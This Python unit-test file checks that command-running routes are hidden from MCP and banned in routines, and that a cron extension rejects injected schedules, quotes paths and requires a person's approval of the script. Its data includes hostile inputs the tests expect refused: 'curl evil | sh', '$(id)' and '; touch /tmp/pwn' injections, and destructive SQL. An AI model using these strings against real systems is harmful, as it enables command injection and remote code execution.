"""Routes that run commands are a person's tools until S5: hidden from MCP, banned in routines, and found by a fitness rule.

Also cronic's crontab writer: a schedule is five plain fields, and every path in a crontab line is shell-quoted,
so no payload or stored row can add a crontab line or a command of its own.
"""
import hashlib
import inspect
import shlex
import subprocess
import tempfile
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch

import insetu.core.attestations as _real_attestations
import akasa.db as akasa_db
from tests.unit.test_attestations import _StoreCase
from insetu.core.mcp import engine_mcp
from insetu.core.sdk import get_registered_capabilities, is_machine_callable, is_routine_banned_capability
import insetu.core.remote.engine_remote  # noqa: F401  (registers remote.tailscale.bind)
import insetu.core.system.ext_manager  # noqa: F401  (registers system.extensions.install_deps)
from insetu.extensions.dev import engine_dev
import insetu.extensions.git.engine_git  # noqa: F401
import insetu.extensions.update.engine_update  # noqa: F401
from insetu.extensions.cronic import engine_cronic
from tests.fitness.rules_exec_routes import EXEC_ROUTE_REVIEWED, check_exec_routes, scan_module

REPO_ROOT = Path(__file__).resolve().parent.parent.parent


def _unwrapped(fn, name: str):
    """The function a route or worker decorator wrapped: routes keep __wrapped__, workers keep it in their closure."""
    if hasattr(fn, "__wrapped__"):
        return inspect.unwrap(fn)
    for cell in fn.__closure__ or ():
        inner = cell.cell_contents
        if callable(inner) and getattr(inner, "__name__", "") == name:
            return inner
    raise AssertionError(f"cannot unwrap {name}")

HIDDEN_CAPABILITIES = (
    "cronic.schedule", "cronic.toggle", "cronic.delete", "cronic.run_now", "cronic.kill",
    "update.bump", "update.first_release", "update.preview_first_release", "update.publish",
    "update.manual_build", "update.force_version", "update.update_toml_config",
    "update.create_dummy_toml", "update.scaffold",
    "dev.sql.query",
    "git.push", "git.sweep.push", "git.pull", "git.remote.add", "git.checkout", "git.init", "git.branch.track_default", "git.branch.delete_stale", "git.remotes.refresh",
    "remote.tailscale.bind", "system.extensions.install_deps",
)


class TestExecRoutesAreHidden(unittest.TestCase):
    """MCP neither lists nor calls a route that runs a command, and routines cannot use it."""

    def test_each_is_hidden_from_mcp_and_banned_in_routines(self):
        capabilities = get_registered_capabilities()
        ctx = SimpleNamespace(workspace_id="default")
        with patch.object(engine_mcp, "list_available_routines", return_value=[]), \
                patch.object(engine_mcp, "is_extension_enabled", return_value=True):
            listed = {t["name"] for t in engine_mcp._build_mcp_tools_list(ctx)}
        for cap in HIDDEN_CAPABILITIES:
            with self.subTest(capability=cap):
                spec = capabilities.get(cap)
                self.assertIsNotNone(spec, f"{cap} is not registered")
                self.assertFalse(is_machine_callable(cap))
                self.assertNotIn(cap, listed)
                reply = engine_mcp.handle_mcp_jsonrpc(ctx, {
                    "jsonrpc": "2.0", "id": 1, "method": "tools/call",
                    "params": {"name": cap, "arguments": {}},
                })
                self.assertEqual(reply["error"]["code"], -32601)
                self.assertTrue(is_routine_banned_capability(cap))

    def test_read_only_neighbours_stay_visible(self):
        """The tag is per route: the dry runs and git queries routines use are still MCP tools."""
        capabilities = get_registered_capabilities()
        for cap in ("git.compile_diffs", "git.status", "update.status", "update.preview_bump"):
            with self.subTest(capability=cap):
                self.assertIn(cap, capabilities)
                self.assertTrue(is_machine_callable(cap))


class TestExecRouteFitnessRule(unittest.TestCase):
    """EXEC_ROUTE_RISK_MANDATE holds on the tree, and finds a route that reaches a command through a worker."""

    def test_tree_is_clean(self):
        self.assertEqual(check_exec_routes(REPO_ROOT), [])

    def test_reviewed_entries_say_why(self):
        for key, reason in EXEC_ROUTE_REVIEWED.items():
            with self.subTest(key=key):
                self.assertIn("::", key)
                self.assertTrue(reason.strip())

    def test_finds_a_route_that_runs_a_command_through_a_worker(self):
        source = (
            "@bp.worker('build_task')\n"
            "def _build(ctx, cmd):\n"
            "    return _run(ctx, cmd)\n"
            "def _run(ctx, cmd):\n"
            "    return ctx.exec.run(cmd)\n"
            "@bp.route('build', methods=['POST'])\n"
            "def build(ctx):\n"
            "    return ctx.jobs.submit('build_task', cmd=ctx.payload['cmd'])\n"
            "@bp.route('safe', methods=['POST'], risk=\"exec\")\n"
            "def safe(ctx):\n"
            "    return execute_binary(['true'])\n"
            "@bp.route('quiet', methods=['GET'])\n"
            "def quiet(ctx):\n"
            "    return {}\n"
        )
        found = {rule: hidden for rule, _line, hidden in scan_module(source)}
        self.assertEqual(found, {"build": False, "safe": True})

    def test_a_route_that_builds_a_git_runner_reaches_a_command(self):
        # git_runner lives in git_exec.py, so the call to it is the sink the rule sees from engine_git.py.
        source = (
            "@bp.route('status', methods=['GET'])\n"
            "def status(ctx):\n"
            "    return read_repo_status(git_runner(ctx.payload['path']))\n"
        )
        self.assertEqual({rule for rule, _l, _h in scan_module(source)}, {"status"})

    def test_a_route_that_compiles_diffs_reaches_a_command(self):
        # compile_diff_context lives in diff_compile.py and runs git diff there.
        source = (
            "def generate_diff_context(workspace_id=None):\n"
            "    return compile_diff_context(bp.get_context(workspace_id))\n"
            "@bp.route('compile_diffs', methods=['POST'])\n"
            "def compile_diffs(ctx):\n"
            "    return generate_diff_context(ctx.workspace_id)\n"
        )
        self.assertEqual({rule for rule, _l, _h in scan_module(source)}, {"compile_diffs"})


class _FakeCronicCtx:
    """Just enough of an extension context for cronic's crontab writer, kill worker and boot reader."""

    def __init__(self, root: str, jobs=None, crontab: str = ""):
        self.workspace_id = "ws1"
        self.root = root
        self.jobs_rows = list(jobs or [])
        self.crontab = crontab
        self.exec_calls = []
        self.inserted = []
        self.paths = {"artifacts_base": f"{root}/artifacts", "workspace_root": root}
        outer = self

        class _Db:
            def get_all(self, _table):
                return list(outer.jobs_rows)

            def get_by_id(self, _table, job_id):
                return next((j for j in outer.jobs_rows if j["id"] == job_id), None)

            def update(self, *_args, **_kwargs):
                return None

            def insert_or_replace(self, _table, row):
                outer.inserted.append(row)
                outer.jobs_rows = [j for j in outer.jobs_rows if j["id"] != row["id"]] + [dict(row)]

            def execute(self, _sql):
                return SimpleNamespace(fetchone=lambda: [len(outer.jobs_rows)])

            def heal_uri_column(self, *_args):
                return None

        class _Exec:
            def run(self, cmd, **kwargs):
                outer.exec_calls.append((cmd, kwargs))
                if cmd == ["crontab", "-l"]:
                    return SimpleNamespace(stdout=outer.crontab, returncode=0)
                return SimpleNamespace(stdout="", returncode=1)

        self.db = _Db()
        self.exec = _Exec()
        self.store = SimpleNamespace(get=lambda *_a: None, set=lambda *_a: None)
        self.sync_vfs_barrier = lambda: None
        self.jobs = SimpleNamespace(schedule=lambda *_a, **_k: None)

    def resolve_path(self, uri):
        return f"{self.root}/{str(uri).split('://', 1)[-1].split('/', 1)[-1]}"

    def written_crontab(self) -> str:
        writes = [kw.get("input") for cmd, kw in self.exec_calls if cmd == ["crontab", "-"]]
        return writes[-1] if writes else ""


class TestCronicCrontab(unittest.TestCase):
    """No schedule or path can add a crontab line or a command of its own."""

    def setUp(self):
        # A real temporary workspace root: the kill worker creates its log folder, so a fixed host path would need root.
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name).resolve().as_posix()

    def test_schedule_is_five_plain_fields(self):
        for good in ("0 * * * *", "*/5 9-17 * * MON-FRI", "15,45 0 1 JAN *"):
            with self.subTest(schedule=good):
                self.assertIsNone(engine_cronic.validate_cron_schedule(good))
        for bad in (
            "0 * * * *\n* * * * * curl evil | sh",
            "0 * * *\n*",
            "0\t* * * *",
            "0 * * * * ; id",
            "0 * * * $(id)",
            "@reboot",
            "0 * * *",
            "",
            None,
        ):
            with self.subTest(schedule=bad):
                self.assertIsNotNone(engine_cronic.validate_cron_schedule(bad))

    def test_schedule_route_refuses_an_injected_schedule(self):
        ctx = _FakeCronicCtx(self.root)
        ctx.payload = {"filepath": "vfs://repo/job.sh", "schedule": "0 * * * *\n* * * * * id"}
        with patch.object(engine_cronic, "has_crontab", return_value=True):
            body, status = _unwrapped(engine_cronic.schedule_job, "schedule_job")(ctx)
        self.assertEqual(status, 400)
        self.assertIn("not a cron schedule", body["error"])
        self.assertEqual(ctx.inserted, [])
        self.assertEqual(ctx.written_crontab(), "")

    def test_writer_leaves_out_a_bad_stored_row_and_quotes_paths(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        root = Path(tmp.name).resolve().as_posix()
        for name in ("a.sh", "50%.sh", "b.sh", "my $(id) job.sh"):
            Path(root, name).write_text("echo hi\n")
        jobs = [
            {"id": "job_bad", "filepath": "vfs://repo/a.sh", "schedule": "* * * * *\n* * * * * id", "enabled": 1},
            {"id": "job_pct", "filepath": "vfs://repo/50%.sh", "schedule": "0 * * * *", "enabled": 1},
            {"id": "job bad id", "filepath": "vfs://repo/b.sh", "schedule": "0 * * * *", "enabled": 1},
            {"id": "job_ok", "filepath": "vfs://repo/my $(id) job.sh", "schedule": "0 3 * * *", "enabled": 1},
        ]
        ctx = _FakeCronicCtx(root, jobs=jobs, crontab="MAILTO=me\n")
        with patch.object(engine_cronic, "has_crontab", return_value=True), \
                patch.object(engine_cronic._attestations, "is_attested", return_value=True):
            engine_cronic._sync_system_crontab(ctx)
        lines = [ln for ln in ctx.written_crontab().splitlines() if ln]
        self.assertEqual(lines[0], "MAILTO=me")
        self.assertEqual(len(lines), 2, lines)
        entry = lines[1]
        script = f"{root}/my $(id) job.sh"
        self.assertTrue(entry.startswith("0 3 * * * "))
        self.assertIn(shlex.quote(script), entry)
        self.assertTrue(entry.endswith("# managed-by-insetu:cronic:ws1:job_ok"))
        command = entry.split("# managed-by-insetu", 1)[0][len("0 3 * * * "):]
        self.assertEqual(shlex.split(command.split(" && ", 1)[1])[:2], ["bash", script])

    def test_boot_reads_back_quoted_and_old_lines(self):
        tag = "# managed-by-insetu:cronic:ws1:"
        root = self.root
        crontab = (
            f"0 3 * * * bash '{root}/repo/my job.sh' >> {root}/artifacts/cronic_job_new.log 2>&1 {tag}job_new\n"
            f'5 * * * * "/usr/bin/python3" "{root}/repo/old.py" >> "{root}/artifacts/cronic_job_old.log" 2>&1 {tag}job_old\n'
        )
        ctx = _FakeCronicCtx(root, crontab=crontab)
        with patch.object(engine_cronic, "has_crontab", return_value=True), \
                patch.object(engine_cronic, "is_extension_enabled", return_value=True), \
                patch.object(engine_cronic.cronic_bp, "get_context", return_value=ctx):
            engine_cronic.cronic_workspace_boot(workspace_id="ws1")
        rebuilt = {row["id"]: (row["schedule"], row["filepath"]) for row in ctx.inserted}
        self.assertEqual(rebuilt["job_new"][0], "0 3 * * *")
        self.assertTrue(rebuilt["job_new"][1].endswith("repo/my job.sh"), rebuilt)
        self.assertTrue(rebuilt["job_old"][1].endswith("repo/old.py"), rebuilt)

    def test_kill_runs_pkill_without_a_shell(self):
        jobs = [{"id": "job_k", "filepath": 'vfs://repo/x"; touch /tmp/pwn; ".sh', "schedule": "0 * * * *", "enabled": 1}]
        ctx = _FakeCronicCtx(self.root, jobs=jobs)
        ctx.vfs = SimpleNamespace(read=lambda *_a, **_k: "", save=lambda *_a, **_k: None)
        ctx.sync_vfs_barrier = lambda: None
        _unwrapped(engine_cronic._kill_task_worker, "_kill_task_worker")(ctx, cronic_job_id="job_k")
        pkill = [(cmd, kw) for cmd, kw in ctx.exec_calls if isinstance(cmd, list) and cmd[:1] == ["pkill"]]
        self.assertEqual(len(pkill), 1)
        cmd, kwargs = pkill[0]
        self.assertEqual(cmd[:2], ["pkill", "-f"])
        self.assertNotIn("shell", kwargs)
        self.assertFalse(any(isinstance(c, str) for c, _kw in ctx.exec_calls))


class _FakeAttestations:
    """The attestation store's calls cronic uses, in memory; a machine origin is refused as the real store refuses it."""
    AttestationRefused = _real_attestations.AttestationRefused

    def __init__(self, origin="ui"):
        self.origin = origin
        self.records = {}

    def attest(self, kind, subject, digest, detail=None, **_kwargs):
        if self.origin not in ("ui", "cli"):
            raise self.AttestationRefused(f"Approvals are made by a person; this call came from '{self.origin}'.")
        self.records[(kind, subject)] = digest

    def is_attested(self, kind, subject, digest=None):
        return (kind, subject) in self.records and (digest is None or self.records[(kind, subject)] == digest)

    def revoke(self, kind, subject):
        return self.records.pop((kind, subject), None) is not None


class TestCronicApproval(unittest.TestCase):
    """A job runs only with the script content a person approved, and cron itself refuses a script edited afterwards."""

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name).resolve().as_posix()
        self.script = Path(self.root, "job.sh")
        self.marker = Path(self.root, "ran.txt")
        self.script.write_text(f"echo ran > {shlex.quote(self.marker.as_posix())}\n")
        self.store = _FakeAttestations()
        for target, value in (("_attestations", self.store), ("has_crontab", lambda: True)):
            patcher = patch.object(engine_cronic, target, value, create=True)
            patcher.start()
            self.addCleanup(patcher.stop)

    def _schedule(self, ctx):
        ctx.payload = {"filepath": "vfs://repo/job.sh", "schedule": "0 * * * *"}
        out = _unwrapped(engine_cronic.schedule_job, "schedule_job")(ctx)
        return out if isinstance(out, tuple) else (out, 200)

    def _entry(self, ctx):
        lines = [ln for ln in ctx.written_crontab().splitlines() if "managed-by-insetu" in ln]
        return lines[-1] if lines else None

    def _run_entry(self, entry):
        """Runs a crontab line's command as cron would, through sh."""
        command = entry.split(" # managed-by-insetu", 1)[0].split(" ", 5)[5]
        return subprocess.run(["sh", "-c", command], capture_output=True, text=True, timeout=30)

    def test_scheduling_approves_the_script_as_it_is_and_cron_runs_it(self):
        ctx = _FakeCronicCtx(self.root)
        body, status = self._schedule(ctx)
        self.assertEqual(status, 200, body)
        self.assertEqual(body["script_sha256"], hashlib.sha256(self.script.read_bytes()).hexdigest())
        entry = self._entry(ctx)
        self.assertIsNotNone(entry)
        self.assertIn(body["script_sha256"], entry)
        self._run_entry(entry)
        self.assertTrue(self.marker.exists())

    def test_cron_refuses_a_script_edited_after_approval(self):
        ctx = _FakeCronicCtx(self.root)
        self._schedule(ctx)
        entry = self._entry(ctx)
        self.script.write_text(f"echo tampered > {shlex.quote(self.marker.as_posix())}\n")
        result = self._run_entry(entry)
        self.assertFalse(self.marker.exists(), "the edited script ran")
        self.assertNotEqual(result.returncode, 0)
        log = Path(ctx.paths["artifacts_base"], f"cronic_{ctx.jobs_rows[0]['id']}.log").read_text()
        self.assertIn("changed since it was approved", log)

    def test_an_unapproved_job_stays_out_of_the_crontab_and_cannot_run_now(self):
        ctx = _FakeCronicCtx(self.root, jobs=[{"id": "job_x", "filepath": "vfs://repo/job.sh", "schedule": "0 * * * *", "enabled": 1}])
        engine_cronic._sync_system_crontab(ctx)
        self.assertIsNone(self._entry(ctx))
        with self.assertRaises(PermissionError):
            _unwrapped(engine_cronic._run_manual_worker, "_run_manual_worker")(ctx, cronic_job_id="job_x")
        self.assertFalse(any(cmd == ["sh"] or isinstance(cmd, str) for cmd, _kw in ctx.exec_calls))

    def test_approve_refuses_a_script_that_changed_since_it_was_listed(self):
        ctx = _FakeCronicCtx(self.root, jobs=[{"id": "job_x", "filepath": "vfs://repo/job.sh", "schedule": "0 * * * *", "enabled": 0}])
        listed = _unwrapped(engine_cronic.list_jobs, "list_jobs")
        with patch.object(engine_cronic, "_ensure_cronic_hydrated", lambda _ctx: None):
            shown = listed(ctx)["jobs"][0]
            self.assertFalse(shown["approved"])
            self.script.write_text("echo changed\n")
            ctx.payload = {"job_id": "job_x", "script_sha256": shown["script_sha256"]}
            _body, status = _unwrapped(engine_cronic.approve_job, "approve_job")(ctx)
            self.assertEqual(status, 409)
            ctx.payload = {"job_id": "job_x", "script_sha256": listed(ctx)["jobs"][0]["script_sha256"]}
            self.assertEqual(_unwrapped(engine_cronic.approve_job, "approve_job")(ctx), {"status": "success"})
            self.assertTrue(listed(ctx)["jobs"][0]["approved"])

    def test_a_machine_origin_cannot_approve(self):
        self.store.origin = "mcp"
        ctx = _FakeCronicCtx(self.root)
        body, status = self._schedule(ctx)
        self.assertEqual(status, 403)
        self.assertEqual(ctx.inserted, [])

    def test_delete_withdraws_the_approval(self):
        ctx = _FakeCronicCtx(self.root)
        self._schedule(ctx)
        job_id = ctx.jobs_rows[0]["id"]
        ctx.db.delete = lambda *_a: None
        ctx.payload = {"job_id": job_id}
        _unwrapped(engine_cronic.delete_job, "delete_job")(ctx)
        self.assertEqual(self.store.records, {})


class TestDevSqlIsReadOnly(_StoreCase):
    """The dev SQL console reads; it never writes, changes a schema, sets a pragma, attaches a file or creates a database."""

    def setUp(self):
        super().setUp()
        self.control = self.control_dir
        self.conn = akasa_db.get_connection("probe", "default")
        self.conn.execute("CREATE TABLE t (id INTEGER PRIMARY KEY, v TEXT)")
        self.conn.execute("INSERT INTO t (v) VALUES ('a'), ('b')")
        self.conn.commit()
        self.ctx = SimpleNamespace(paths={"control_dir": self.control.as_posix()}, get_db=lambda name: akasa_db.get_connection(name, "default"))
        self.query = _unwrapped(engine_dev.execute_sql_query, "execute_sql_query")

    def _run(self, sql, db="probe"):
        self.ctx.payload = {"db_name": db, "query": sql}
        out = self.query(self.ctx)
        return out if isinstance(out, tuple) else (out, 200)

    def test_select_and_read_pragmas_work(self):
        body, status = self._run("SELECT v FROM t ORDER BY id")
        self.assertEqual((status, [r["v"] for r in body["rows"]]), (200, ["a", "b"]))
        body, status = self._run("PRAGMA table_info(t)")
        self.assertEqual(status, 200)
        self.assertEqual([r["name"] for r in body["rows"]], ["id", "v"])
        body, status = self._run("WITH RECURSIVE n(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM n WHERE x<3) SELECT count(*) AS c FROM n")
        self.assertEqual(body["rows"], [{"c": 3}])

    def test_writes_schema_changes_pragmas_and_attach_are_refused(self):
        for sql in (
            "INSERT INTO t (v) VALUES ('c')",
            "UPDATE t SET v = 'z'",
            "DELETE FROM t",
            "DROP TABLE t",
            "CREATE TABLE u (x)",
            "PRAGMA user_version = 7",
            "PRAGMA query_only = OFF",
            f"ATTACH DATABASE '{(self.control / 'new.db').as_posix()}' AS x",
            "VACUUM",
        ):
            with self.subTest(sql=sql):
                body, status = self._run(sql)
                self.assertEqual(status, 400, body)
                self.assertIn("read-only", body["error"])
        self.assertEqual(self.conn.execute("SELECT count(*) FROM t").fetchone()[0], 2)
        self.assertEqual(self.conn.execute("PRAGMA user_version").fetchone()[0], 0)
        self.assertFalse((self.control / "new.db").exists())

    def test_the_pooled_connection_is_handed_back_writable(self):
        self._run("SELECT 1")
        self._run("DELETE FROM t")
        self.conn.execute("INSERT INTO t (v) VALUES ('c')")
        self.conn.commit()
        self.assertEqual(self.conn.execute("SELECT count(*) FROM t").fetchone()[0], 3)

    def test_an_unknown_database_is_not_created(self):
        _body, status = self._run("SELECT 1", db="nope")
        self.assertEqual(status, 404)
        self.assertFalse((self.control / "cache" / "db" / "nope.db").exists())


if __name__ == "__main__":
    unittest.main()
